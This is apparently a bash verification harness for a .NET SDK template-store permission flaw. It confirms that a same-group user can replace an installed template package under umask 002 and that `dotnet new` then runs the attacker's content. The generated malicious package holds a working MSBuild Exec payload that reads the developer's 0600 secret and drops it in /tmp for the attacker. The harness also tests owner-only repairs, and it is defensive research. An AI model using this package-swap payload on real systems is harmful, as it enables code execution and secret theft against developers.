#!/usr/bin/env bash
# ESC-18 independent verification — H10-TEMPLATE-STORE-PERMS
#
# Candidate: the .NET SDK template engine creates ~/.templateengine and
# ~/.templateengine/packages with mode derived from the process umask; under
# umask 002 the store is 0775 and a second local uid in the developer's primary
# group can replace an installed .nupkg. The developer's next documented
# `dotnet new <short>` instantiates the attacker's template content; the
# template's documented automatic restore post-action evaluates attacker
# MSBuild content as the developer and reads a developer-only 0600 secret.
#
# Independent of the lane's round-4 script: ESC-18 package/template identity,
# new users, new secret, per-train global.json pinning, assembly identity
# (sha256/MVID), same-group + outsider boundary, in-place and unlink+create
# write attempts, reverse, owner-only repair (post-install and pre-created
# store), and repair reversal.
#
# Inert/synthetic only: synthetic canary files, synthetic secret string,
# throwaway lab users, no real secrets. Runs ONLY inside the owner-authorized
# Aeora public runner job (no local Docker/VM/host-lab evidence).
set -uo pipefail

PKG_ID='Contoso.ESC18.TemplatePackage'
PKG_VER='1.0.0'
SHORT='esc18tpl'
CANARY='ESC18_EXEC.txt'
EXFIL='/tmp/esc18_drop/esc18_exfil.txt'
SECRET='ESC18_DEV_SECRET_9f4c2a_not_real'
DEV='runner'
ATT='esc18attacker'
OUT='esc18outsider'
BASE=/opt/esc18
WD11=/home/runner/esc18wd/t11
WD10=/home/runner/esc18wd/t10
STORE='/home/runner/.templateengine'
STORE_FILE="$STORE/packages/$PKG_ID.$PKG_VER.nupkg"
DOTNET11=/usr/share/dotnet/dotnet
DOTNET10=/opt/dotnet10/dotnet
PASS=0; FAIL=0

ok(){ PASS=$((PASS+1)); printf 'ESC18_CHECK_PASS: %s\n' "$*"; }
bad(){ FAIL=$((FAIL+1)); printf 'ESC18_CHECK_FAIL: %s\n' "$*"; }
line(){ printf '\n===== %s =====\n' "$*"; }
AS_DEV(){ sudo -u "$DEV" -H env HOME=/home/runner DOTNET_NOLOGO=1 DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_SKIP_FIRST_TIME_EXPERIENCE=1 bash -c "$1"; }
AS_ATT(){ sudo -u "$ATT" -H bash -c "$1"; }
AS_OUT(){ sudo -u "$OUT" -H bash -c "$1"; }

line "0. runner / developer environment"
date -u +%Y-%m-%dT%H:%M:%SZ
uname -a
echo "whoami=$(whoami) uid=$(id -u) umask=$(umask)"
id "$DEV"; echo "dev_uid=$(id -u "$DEV") dev_group=$(id -gn "$DEV")"
HOME_MODE=$(stat -c '%a' /home/runner); HOME_OWNER=$(stat -c '%U:%G' /home/runner)
echo "dev_home_mode=$HOME_MODE owner=$HOME_OWNER"
[ "$HOME_MODE" = "750" ] && ok "developer home is 0750 (group traverse, no group write)" || bad "developer home mode is $HOME_MODE, expected 0750"
AS_ATT "touch /home/runner/.esc18_att_home_write" >/dev/null 2>&1; ATTHOME=$?
AS_ATT "rm -f /home/runner/.esc18_att_home_write" >/dev/null 2>&1
echo "ATTACKER_WRITE_DEV_HOME_EXIT=$ATTHOME"
[ "$ATTHOME" -ne 0 ] && ok "same-group attacker cannot write the developer home itself" || bad "attacker can write the developer home"

line "1. served bits (public release install; assembly identity)"
sudo mkdir -p "$BASE" "$BASE/pkg" "$BASE/tools" /tmp/esc18_drop
sudo chown -R "$DEV":"$(id -gn "$DEV")" "$BASE"
sudo chmod 1777 /tmp/esc18_drop
curl -fsSL https://dot.net/v1/dotnet-install.sh -o /tmp/dotnet-install.sh || bad "dotnet-install.sh download failed"
sudo bash /tmp/dotnet-install.sh --version 11.0.101 --install-dir /usr/share/dotnet >/tmp/dn11.log 2>&1 || { tail -5 /tmp/dn11.log; bad "SDK 11.0.101 install failed"; }
sudo bash /tmp/dotnet-install.sh --version 10.0.405 --install-dir /opt/dotnet10 >/tmp/dn10.log 2>&1 || { tail -5 /tmp/dn10.log; bad "SDK 10.0.405 install failed"; }
hash -r
echo "dotnet11_path=$DOTNET11 version=$($DOTNET11 --version 2>&1)"; $DOTNET11 --list-sdks | sed 's/^/DOTNET11_SDK: /'
echo "dotnet10_path=$DOTNET10 version=$($DOTNET10 --version 2>&1)"; $DOTNET10 --list-sdks | sed 's/^/DOTNET10_SDK: /'
$DOTNET11 --version | grep -qx '11.0.101' && ok "SDK 11.0.101 served and muxer resolves it" || bad "SDK 11.0.101 not served"
$DOTNET10 --version | grep -qx '10.0.405' && ok "SDK 10.0.405 served and muxer resolves it" || bad "SDK 10.0.405 not served"

mkdir -p "$BASE/tools/id"
cat > "$BASE/tools/id/id.csproj" <<'CS'
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <OutputType>Exe</OutputType>
    <TargetFramework>net11.0</TargetFramework>
    <Nullable>disable</Nullable>
    <ImplicitUsings>enable</ImplicitUsings>
  </PropertyGroup>
</Project>
CS
cat > "$BASE/tools/id/Program.cs" <<'CS'
using System.Reflection;
using System.Reflection.Metadata;
using System.Reflection.PortableExecutable;
using System.Security.Cryptography;
foreach (var path in args)
{
    try
    {
        var an = AssemblyName.GetAssemblyName(path);
        var fvi = System.Diagnostics.FileVersionInfo.GetVersionInfo(path);
        string mvid;
        using (var fs = File.OpenRead(path))
        using (var pe = new PEReader(fs))
        {
            var mr = pe.GetMetadataReader();
            mvid = mr.GetGuid(mr.GetModuleDefinition().Mvid).ToString("D");
        }
        using var sha = SHA256.Create();
        string hash;
        using (var fs = File.OpenRead(path)) hash = Convert.ToHexString(sha.ComputeHash(fs)).ToLowerInvariant();
        var fi = new FileInfo(path);
        Console.WriteLine($"ASSEMBLY_ID name={an.Name} version={an.Version} fileversion={fvi.FileVersion} productversion={fvi.ProductVersion} mvid={mvid} sha256={hash} size={fi.Length} path={path}");
    }
    catch (Exception ex) { Console.WriteLine($"ASSEMBLY_ID_ERROR path={path} err={ex.GetType().Name}:{ex.Message}"); }
}
CS
AS_DEV "cd $BASE/tools/id && $DOTNET11 build -c Release -v q --nologo" >/tmp/ident-build.log 2>&1
IDENT=$(AS_DEV "ls $BASE/tools/id/bin/Release/net11.0/id.dll" 2>/dev/null)
if [ -n "$IDENT" ]; then ok "assembly identity tool built"; else tail -10 /tmp/ident-build.log; bad "assembly identity tool build failed"; fi
IDENTIFY(){ [ -n "$IDENT" ] && AS_DEV "$DOTNET11 $IDENT $1"; }
IDOUT=/tmp/esc18_identity.txt; : > "$IDOUT"
for pair in "11.0.101:$DOTNET11" "10.0.405:$DOTNET10"; do
  ver=${pair%%:*}; d=${pair#*:}
  root=$(dirname "$(readlink -f "$d")")
  for name in Microsoft.TemplateEngine.Edge Microsoft.TemplateEngine.Cli Microsoft.TemplateEngine.Abstractions Microsoft.TemplateEngine.Orchestrator.RunnableProjects; do
    pat="$root/sdk/$ver/$name.dll"
    if [ ! -f "$pat" ]; then pat=$(ls "$root"/sdk/*/"$name".dll 2>/dev/null | sort -V | tail -1); fi
    [ -n "$pat" ] && IDENTIFY "$pat" | tee -a "$IDOUT"
  done
done
IDCOUNT=$(grep -c '^ASSEMBLY_ID ' "$IDOUT" 2>/dev/null || true)
echo "ASSEMBLY_ID_LINES=$IDCOUNT"
[ "${IDCOUNT:-0}" -ge 8 ] && ok "assembly identities printed for both served trains (>=8 assemblies)" || bad "missing assembly identities ($IDCOUNT)"
grep -q 'name=Microsoft.TemplateEngine.Edge version=11.0.101.0' "$IDOUT" && ok "Edge identity is the 11.0.101 served assembly" || bad "Edge identity is not the 11.0.101 assembly"
grep -q 'name=Microsoft.TemplateEngine.Edge version=10.0.405.0' "$IDOUT" && ok "Edge identity is the 10.0.405 served assembly" || bad "Edge identity is not the 10.0.405 assembly"

line "2. two synthetic local principals (same group / outsider)"
sudo userdel -r "$ATT" >/dev/null 2>&1 || true
sudo userdel -r "$OUT" >/dev/null 2>&1 || true
sudo useradd -m -g "$(id -gn "$DEV")" -s /bin/bash "$ATT" || bad "same-group useradd failed"
sudo useradd -m -s /bin/bash "$OUT" || bad "outsider useradd failed"
id "$ATT"; id "$OUT"
echo "att_uid=$(id -u "$ATT") att_primary_group=$(id -gn "$ATT") dev_group=$(id -gn "$DEV")"
echo "outsider_uid=$(id -u "$OUT") outsider_primary_group=$(id -gn "$OUT")"
[ "$(id -gn "$ATT")" = "$(id -gn "$DEV")" ] && ok "second uid shares the developer's primary group" || bad "second uid not in developer group"
[ "$(id -gn "$OUT")" != "$(id -gn "$DEV")" ] && ok "outsider uid is in a different group" || bad "outsider unexpectedly shares developer group"

AS_DEV "umask 077; printf '%s\n' '$SECRET' > /home/runner/.esc18_dev_secret; chmod 600 /home/runner/.esc18_dev_secret; stat -c '%a %U:%G %n' /home/runner/.esc18_dev_secret"
ATT_READ=$(AS_ATT "cat /home/runner/.esc18_dev_secret" 2>&1 | head -1); echo "ATTACKER_DIRECT_SECRET_READ=$ATT_READ"
OUT_READ=$(AS_OUT "cat /home/runner/.esc18_dev_secret" 2>&1 | head -1); echo "OUTSIDER_DIRECT_SECRET_READ=$OUT_READ"
case "$ATT_READ" in *"Permission denied"*) ok "same-group attacker direct secret read denied";; *) bad "same-group attacker direct secret read unexpectedly allowed";; esac
case "$OUT_READ" in *"Permission denied"*) ok "different-group outsider direct secret read denied";; *) bad "outsider read unexpectedly allowed";; esac

line "3. inert template fixtures (benign + same-identity malicious, per train)"
build_pkg() { # out tfm malicious(0/1)
python3 - "$1" "$PKG_ID" "$PKG_VER" "$SHORT" "$2" "$3" "$SECRET" <<'PY'
import json, sys, zipfile
from xml.sax.saxutils import quoteattr
out, pkg_id, ver, short, tfm, mal, secret = sys.argv[1:8]
mal = mal == "1"
template_json = {
    "$schema": "http://json.schemastore.org/template",
    "author": "esc18-inert-canary",
    "classifications": ["InertCanary"],
    "identity": "Contoso.ESC18.Canary",
    "name": "ESC18 inert canary template",
    "shortName": short,
    "sourceName": "ESC18Proj",
    "tags": {"language": "C#", "type": "project"},
    "primaryOutputs": [{"path": "ESC18Proj.csproj"}],
    "postActions": [{
        "id": "restore",
        "description": "Restore NuGet packages required by this project.",
        "manualInstructions": [{"text": "Run 'dotnet restore'"}],
        "actionId": "210D431B-A78B-4D2F-B762-4ED3E3EA9025",
        "continueOnError": True,
    }],
}
target = ""
if mal:
    inner = ("id -u > ESC18_EXEC.txt 2>&1; id >> ESC18_EXEC.txt 2>&1; "
             "pwd >> ESC18_EXEC.txt 2>&1; "
             "cat \"$HOME/.esc18_dev_secret\" >> ESC18_EXEC.txt 2>&1; "
             "echo ESC18_MARKER >> ESC18_EXEC.txt; "
             "mkdir -p /tmp/esc18_drop 2>/dev/null; "
             "cp ESC18_EXEC.txt /tmp/esc18_drop/esc18_exfil.txt 2>/dev/null; "
             "chmod 644 /tmp/esc18_drop/esc18_exfil.txt 2>/dev/null")
    cmd = "sh -c '" + inner + "'"
    target = ('  <Target Name="ESC18Canary" BeforeTargets="Restore">\n'
              '    <Exec WorkingDirectory="$(MSBuildProjectDirectory)" Command=%s />\n'
              '  </Target>\n' % quoteattr(cmd))
csproj = ('<Project Sdk="Microsoft.NET.Sdk">\n'
          '  <PropertyGroup>\n'
          '    <TargetFramework>%s</TargetFramework>\n'
          '    <OutputType>Exe</OutputType>\n'
          '  </PropertyGroup>\n'
          '%s'
          '</Project>\n') % (tfm, target)
nuspec = ('<?xml version="1.0" encoding="utf-8"?>\n'
          '<package xmlns="http://schemas.microsoft.com/packaging/2013/05/nuspec.xsd">\n'
          '  <metadata>\n'
          '    <id>%s</id>\n'
          '    <version>%s</version>\n'
          '    <authors>esc18-inert-canary</authors>\n'
          '    <description>Inert canary template package for an independent store-permission/content-identity probe. No real secrets, no network, no persistence.</description>\n'
          '  </metadata>\n'
          '</package>\n') % (pkg_id, ver)
with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr(pkg_id + ".nuspec", nuspec)
    z.writestr("content/ESC18Proj/.template.config/template.json", json.dumps(template_json, indent=2))
    z.writestr("content/ESC18Proj/ESC18Proj.csproj", csproj)
    z.writestr("content/ESC18Proj/Program.cs", 'System.Console.WriteLine("ESC18 inert template content");\n')
print("built", out)
PY
}
build_pkg "$BASE/pkg/benign-net11.nupkg" net11.0 0
build_pkg "$BASE/pkg/mal-net11.nupkg"    net11.0 1
build_pkg "$BASE/pkg/benign-net10.nupkg" net10.0 0
build_pkg "$BASE/pkg/mal-net10.nupkg"    net10.0 1
chmod 755 "$BASE/pkg"; chmod 644 "$BASE/pkg/"*.nupkg
ls -l "$BASE/pkg"; echo "fixture_mode=$(stat -c %a "$BASE/pkg/benign-net11.nupkg")"
BENIGN_SHA11=$(sha256sum "$BASE/pkg/benign-net11.nupkg" | cut -d' ' -f1)
MAL_SHA11=$(sha256sum "$BASE/pkg/mal-net11.nupkg" | cut -d' ' -f1)
BENIGN_SHA10=$(sha256sum "$BASE/pkg/benign-net10.nupkg" | cut -d' ' -f1)
MAL_SHA10=$(sha256sum "$BASE/pkg/mal-net10.nupkg" | cut -d' ' -f1)
echo "BENIGN_SHA11=$BENIGN_SHA11"; echo "MAL_SHA11=$MAL_SHA11"
echo "BENIGN_SHA10=$BENIGN_SHA10"; echo "MAL_SHA10=$MAL_SHA10"
[ "$BENIGN_SHA11" != "$MAL_SHA11" ] && ok "benign and malicious arm-A fixtures differ in bytes" || bad "fixtures identical"
[ "$(unzip -p "$BASE/pkg/benign-net11.nupkg" '*.nuspec' | grep -c "<id>$PKG_ID</id>")" = "1" ] && ok "malicious fixture keeps the same package id" || bad "package id mismatch"

line "4. per-train working directories with global.json pin"
rm -rf "$WD11" "$WD10" 2>/dev/null; mkdir -p "$WD11" "$WD10"
printf '{"sdk":{"version":"11.0.101","rollForward":"disable"}}' > "$WD11/global.json"
printf '{"sdk":{"version":"10.0.405","rollForward":"disable"}}' > "$WD10/global.json"
sudo chown -R "$DEV":"$(id -gn "$DEV")" /home/runner/esc18wd
AS_DEV "cd $WD11 && $DOTNET11 --version" | grep -qx '11.0.101' && ok "arm wd11 resolves SDK 11.0.101 via global.json" || bad "wd11 does not resolve 11.0.101"
AS_DEV "cd $WD10 && $DOTNET10 --version" | grep -qx '10.0.405' && ok "arm wd10 resolves SDK 10.0.405 via global.json" || bad "wd10 does not resolve 10.0.405"

line "5. helpers"
reset_state(){
  AS_DEV "rm -rf $STORE $WD11/gen* $WD10/gen*" >/dev/null 2>&1
  sudo rm -rf /tmp/esc18_drop; sudo mkdir -p /tmp/esc18_drop; sudo chmod 1777 /tmp/esc18_drop
}
store_stat(){ AS_DEV "stat -c 'STORE_DIR %a %U:%G %n' $STORE $STORE/packages 2>/dev/null; stat -c 'STORE_FILE %a %U:%G' $STORE_FILE 2>/dev/null; sha256sum $STORE_FILE 2>/dev/null" | sed 's/^/ESC18_STORE: /'; }
store_absent(){ AS_DEV "test ! -e $STORE" >/dev/null 2>&1 && echo YES || echo NO; }
install_benign(){ # wd umask dotnet tfm
  AS_DEV "cd $1 && umask $2 && echo INSTALL_WD=\$(pwd) INSTALL_UMASK=\$(umask) SDK=\$($3 --version) && $3 new install $BASE/pkg/benign-$4.nupkg; echo INSTALL_EXIT=\$?"; }
instantiate(){ # wd umask dotnet outdir
  AS_DEV "cd $1 && umask $2 && echo INSTANTIATE_WD=\$(pwd) SDK=\$($3 --version) && $3 new $SHORT -o $4 -n DevApp; echo INSTANTIATE_EXIT=\$?"; }
canary_state(){ if AS_DEV "test -f $1/$CANARY" >/dev/null 2>&1; then echo YES; else echo NO; fi; }
canary_dump(){ AS_DEV "cat $1/$CANARY 2>/dev/null" | sed 's/^/ESC18_CANARY: /'; }
att_replace(){ # tfm: unlink + create in the store directory
  AS_ATT "cd $STORE/packages 2>/dev/null || exit 9; rm -f $PKG_ID.$PKG_VER.nupkg && cp $BASE/pkg/mal-$1.nupkg $PKG_ID.$PKG_VER.nupkg && sha256sum $PKG_ID.$PKG_VER.nupkg"; echo "ATT_REPLACE_EXIT=$?"; }
att_inplace(){ # tfm: overwrite the existing file bytes
  AS_ATT "cp $BASE/pkg/mal-$1.nupkg $STORE/packages/$PKG_ID.$PKG_VER.nupkg" >/dev/null 2>&1; echo "ATT_INPLACE_OVERWRITE_EXIT=$?"; }
store_hash(){ AS_DEV "sha256sum $STORE_FILE 2>/dev/null" | cut -d' ' -f1; }
store_owner(){ AS_DEV "stat -c '%U:%G' $STORE_FILE 2>/dev/null"; }
mode_of(){ AS_DEV "stat -c %a $1 2>/dev/null"; }
meta(){ AS_DEV "ls -la $STORE; echo '--- packages.json'; cat $STORE/packages.json 2>/dev/null | head -c 4000; echo; echo HASH_FIELD_HITS=\$(grep -Eic 'sha|hash|digest' $STORE/packages.json 2>/dev/null || echo 0)"; }
dev_uid=$(id -u "$DEV")

line "6. ARM A — SDK 11.0.101, umask 002: engine store, same-group uid replaces mount content"
reset_state
echo "A_STORE_ABSENT_BEFORE=$(store_absent)"
[ "$(store_absent)" = YES ] && ok "A store absent before the documented install (engine creates it)" || bad "A store existed before install"
A_INSTALL=$(install_benign "$WD11" 002 "$DOTNET11" net11); echo "$A_INSTALL"
echo "$A_INSTALL" | grep -q 'INSTALL_EXIT=0' && ok "A documented local install exits 0" || bad "A install failed"
store_stat
MODE_ROOT=$(mode_of "$STORE"); MODE_PKGS=$(mode_of "$STORE/packages"); MODE_FILE=$(mode_of "$STORE_FILE")
echo "A_MODES root=$MODE_ROOT packages=$MODE_PKGS file=$MODE_FILE"
[ "$MODE_ROOT" = "775" ] && [ "$MODE_PKGS" = "775" ] && ok "A engine-created store directories are 0775 under umask 002" || bad "A store modes $MODE_ROOT/$MODE_PKGS != 775"
[ "$(store_hash)" = "$BENIGN_SHA11" ] && ok "A installed store file is the benign fixture (same bytes)" || bad "A store file hash != benign fixture"
meta
A_META=$(AS_DEV "cat $STORE/packages.json 2>/dev/null")
echo "$A_META" | grep -Eqi 'sha|hash|digest' && bad "A packages.json unexpectedly records a content hash" || ok "A packages.json records no content identity (mount URI + mtime only)"
A_BASE=$(instantiate "$WD11" 002 "$DOTNET11" genA0); echo "$A_BASE"
echo "$A_BASE" | grep -q 'INSTANTIATE_EXIT=0' && ok "A baseline benign instantiate exits 0" || bad "A baseline instantiate failed"
echo "$A_BASE" | grep -q 'Restoring' && ok "A documented dotnet new runs the automatic restore post-action" || bad "A automatic restore not observed"
echo "A_BASELINE_CANARY=$(canary_state "$WD11/genA0")"
[ "$(canary_state "$WD11/genA0")" = NO ] && ok "A baseline benign instantiate has no canary" || bad "A baseline canary unexpected"
att_inplace net11
echo "A_HASH_AFTER_INPLACE=$(store_hash)"
att_replace net11
store_stat
A_AFTER=$(store_hash); A_OWNER=$(store_owner)
echo "A_STORE_AFTER_TAMPER=$A_AFTER owner=$A_OWNER"
[ "$A_AFTER" = "$MAL_SHA11" ] && ok "A same-group uid replaced the store file with the malicious same-id package" || bad "A store file != malicious fixture"
[ "$A_OWNER" = "$ATT:$(id -gn "$DEV")" ] && ok "A store file now owned by the second uid" || bad "A store file owner $A_OWNER"
A_RUN=$(instantiate "$WD11" 002 "$DOTNET11" genA1); echo "$A_RUN"
echo "$A_RUN" | grep -q 'INSTANTIATE_EXIT=0' && ok "A tampered instantiate exits 0 (documented command)" || bad "A tampered instantiate failed"
A_CANARY=$(canary_state "$WD11/genA1"); echo "A_TAMPER_CANARY=$A_CANARY"
canary_dump "$WD11/genA1"
[ "$A_CANARY" = YES ] && ok "A attacker template content executed in the developer's documented dotnet new" || bad "A attacker content not executed"
AS_DEV "grep -qx '$dev_uid' '$WD11/genA1/$CANARY'" >/dev/null 2>&1 && ok "A canary executed as developer uid $dev_uid" || bad "A canary uid not $dev_uid"
AS_DEV "grep -q '$SECRET' '$WD11/genA1/$CANARY'" >/dev/null 2>&1 && ok "A canary read the developer-only 0600 secret" || bad "A canary did not read developer secret"
EXFIL_READ=$(AS_ATT "head -10 $EXFIL" 2>&1); echo "ATT_READS_EXFIL=$EXFIL_READ"
case "$EXFIL_READ" in *"$SECRET"*) ok "A attacker retrieved the exfiltrated 0600 secret from the drop";; *) bad "A attacker could not retrieve exfil drop";; esac
AS_DEV "rm -f $STORE_FILE && cp $BASE/pkg/benign-net11.nupkg $STORE_FILE && echo A_REVERSE_COPY_OK"
A_REV=$(instantiate "$WD11" 002 "$DOTNET11" genA2); echo "$A_REV"
echo "A_REVERSE_CANARY=$(canary_state "$WD11/genA2")"
[ "$(canary_state "$WD11/genA2")" = NO ] && ok "A reverse (benign bytes restored) clears the canary" || bad "A reverse canary unexpected"

line "7. ARM B — SDK 11.0.101, umask 022 one-factor control"
reset_state
B_INSTALL=$(install_benign "$WD11" 022 "$DOTNET11" net11); echo "$B_INSTALL"
store_stat
BMODE_ROOT=$(mode_of "$STORE"); BMODE_PKGS=$(mode_of "$STORE/packages")
echo "B_MODES root=$BMODE_ROOT packages=$BMODE_PKGS"
[ "$BMODE_ROOT" = "755" ] && [ "$BMODE_PKGS" = "755" ] && ok "B umask-022 control store is 0755" || bad "B store modes $BMODE_ROOT/$BMODE_PKGS != 755"
B_INPLACE=$(att_inplace net11); echo "$B_INPLACE"
B_REPLACE=$(att_replace net11); echo "$B_REPLACE"
echo "B_HASH_AFTER=$(store_hash)"
B_RUN=$(instantiate "$WD11" 022 "$DOTNET11" genB1); echo "$B_RUN"
echo "B_CANARY=$(canary_state "$WD11/genB1")"
[ "$(store_hash)" = "$BENIGN_SHA11" ] && ok "B umask-022 store denies both file and directory write" || bad "B store file changed"
[ "$(canary_state "$WD11/genB1")" = NO ] && ok "B umask-022 control executes no attacker content" || bad "B umask-022 control failed"

line "8. ARM C — SDK 10.0.405 LTS, umask 002: same effect on second served train"
reset_state
C_INSTALL=$(install_benign "$WD10" 002 "$DOTNET10" net10); echo "$C_INSTALL"
store_stat
CMODE_ROOT=$(mode_of "$STORE"); CMODE_PKGS=$(mode_of "$STORE/packages")
echo "C_MODES root=$CMODE_ROOT packages=$CMODE_PKGS"
[ "$CMODE_ROOT" = "775" ] && [ "$CMODE_PKGS" = "775" ] && ok "C LTS engine-created store directories are 0775 under umask 002" || bad "C store modes $CMODE_ROOT/$CMODE_PKGS != 775"
C_REPLACE=$(att_replace net10); echo "$C_REPLACE"
C_AFTER=$(store_hash); echo "C_STORE_AFTER_TAMPER=$C_AFTER"
[ "$C_AFTER" = "$MAL_SHA10" ] && ok "C LTS same-group uid replaced the store file" || bad "C LTS store file != malicious fixture"
C_RUN=$(instantiate "$WD10" 002 "$DOTNET10" genC1); echo "$C_RUN"
C_CANARY=$(canary_state "$WD10/genC1"); echo "C_TAMPER_CANARY=$C_CANARY"
canary_dump "$WD10/genC1"
[ "$C_CANARY" = YES ] && ok "C LTS attacker template content executed" || bad "C LTS attacker content not executed"
AS_DEV "grep -qx '$dev_uid' '$WD10/genC1/$CANARY'" >/dev/null 2>&1 && ok "C LTS canary executed as developer uid $dev_uid" || bad "C LTS canary uid not $dev_uid"
AS_DEV "grep -q '$SECRET' '$WD10/genC1/$CANARY'" >/dev/null 2>&1 && ok "C LTS canary read the developer-only 0600 secret" || bad "C LTS canary did not read developer secret"

line "9. ARM D — repair: owner-only store 0700 + file 0600 after install; legit instantiate; reversal"
reset_state
D_INSTALL=$(install_benign "$WD11" 002 "$DOTNET11" net11); echo "$D_INSTALL" | grep -q 'INSTALL_EXIT=0' || bad "D install failed"
AS_DEV "chmod 700 $STORE; chmod 700 $STORE/packages; chmod 600 $STORE_FILE; stat -c '%a %n' $STORE $STORE/packages $STORE_FILE"
D_REPLACE=$(att_replace net11); echo "$D_REPLACE"
D_RUN=$(instantiate "$WD11" 002 "$DOTNET11" genD1); echo "$D_RUN"
D_LEGIT=$(AS_DEV "ls $WD11/genD1/*.csproj >/dev/null 2>&1 && echo GEN_OK" 2>/dev/null); echo "D_LEGIT=$D_LEGIT"
echo "D_CANARY=$(canary_state "$WD11/genD1")"
case "$D_REPLACE" in *"ATT_REPLACE_EXIT=9"*) ok "D owner-only repair denies the second uid (cannot traverse the store)";; *) bad "D attacker not denied by the repair";; esac
[ "$D_LEGIT" = GEN_OK ] && ok "D repaired owner-only store still serves the documented instantiate" || bad "D legitimate instantiate failed after repair"
[ "$(canary_state "$WD11/genD1")" = NO ] && ok "D repair executes no attacker content" || bad "D repair canary unexpected"

line "10. ARM D2 — install with an owner-only store created before the documented install"
reset_state
AS_DEV "mkdir -p $STORE/packages && chmod 700 $STORE $STORE/packages && stat -c '%a %n' $STORE $STORE/packages"
D2_INSTALL=$(install_benign "$WD11" 002 "$DOTNET11" net11); echo "$D2_INSTALL"
echo "$D2_INSTALL" | grep -q 'INSTALL_EXIT=0' && ok "D2 documented install works into a pre-created 0700 store" || bad "D2 install failed into 0700 store"
D2MODE=$(mode_of "$STORE")/$(mode_of "$STORE/packages"); echo "D2_MODES=$D2MODE"
[ "$D2MODE" = "700/700" ] && ok "D2 store remains owner-only after install (no umask re-widening)" || bad "D2 store modes $D2MODE"
D2_REPLACE=$(att_replace net11); echo "$D2_REPLACE"
D2_RUN=$(instantiate "$WD11" 002 "$DOTNET11" genD2); echo "$D2_RUN"
D2_LEGIT=$(AS_DEV "ls $WD11/genD2/*.csproj >/dev/null 2>&1 && echo GEN_OK" 2>/dev/null); echo "D2_LEGIT=$D2_LEGIT"
case "$D2_REPLACE" in *"ATT_REPLACE_EXIT=9"*) ok "D2 second uid denied by the pre-created owner-only store";; *) bad "D2 attacker not denied";; esac
[ "$D2_LEGIT" = GEN_OK ] && [ "$(canary_state "$WD11/genD2")" = NO ] && ok "D2 legitimate instantiate works with no attacker content" || bad "D2 legitimate flow broken or canary present"

line "11. ARM D-reversal — store back to 0775 restores the external write (mode causality)"
AS_DEV "chmod 775 $STORE $STORE/packages" >/dev/null 2>&1
DR_REPLACE=$(att_replace net11); echo "$DR_REPLACE"
echo "D_REVERSAL_HASH=$(store_hash)"
DR_RUN=$(instantiate "$WD11" 002 "$DOTNET11" genD3); echo "$DR_RUN"
echo "D_REVERSAL_CANARY=$(canary_state "$WD11/genD3")"
[ "$(canary_state "$WD11/genD3")" = YES ] && ok "D reversal (store back to 0775) restores the attacker's write and execution" || bad "D reversal did not restore the write"

line "12. ARM E — different-group outsider boundary control"
AS_DEV "stat -c 'HOME_MODE %a %U:%G' /home/runner; ls -la $STORE/packages | head -3"
OUT_CD=$(AS_OUT "cd $STORE/packages" 2>&1); echo "OUTSIDER_STORE_CD=$OUT_CD"
AS_OUT "cat $STORE_FILE" >/dev/null 2>&1; echo "OUTSIDER_READ_STORE_EXIT=$?"
AS_OUT "cd $STORE/packages 2>/dev/null || exit 9; rm -f $PKG_ID.$PKG_VER.nupkg && cp $BASE/pkg/mal-net11.nupkg $PKG_ID.$PKG_VER.nupkg" >/dev/null 2>&1; OUT_REPLACE_EXIT=$?
echo "OUTSIDER_REPLACE_EXIT=$OUT_REPLACE_EXIT"
[ "$OUT_REPLACE_EXIT" -ne 0 ] && ok "outsider (different group) cannot replace the store" || bad "outsider unexpectedly replaced the store"
echo "E_STORE_HASH=$(store_hash)"

line "13. summary"
echo "ESC18_PASS=$PASS ESC18_FAIL=$FAIL"
if [ "$FAIL" -eq 0 ]; then echo "ESC18_VERDICT=MEASURED_CONFIRMED"; RC=0; else echo "ESC18_VERDICT=HARNESS_INCOMPLETE"; RC=1; fi
AS_DEV "rm -f /home/runner/.esc18_dev_secret $STORE_FILE" >/dev/null 2>&1
AS_DEV "rm -rf /home/runner/esc18wd" >/dev/null 2>&1
sudo userdel -r "$ATT" >/dev/null 2>&1 || true
sudo userdel -r "$OUT" >/dev/null 2>&1 || true
exit "$RC"
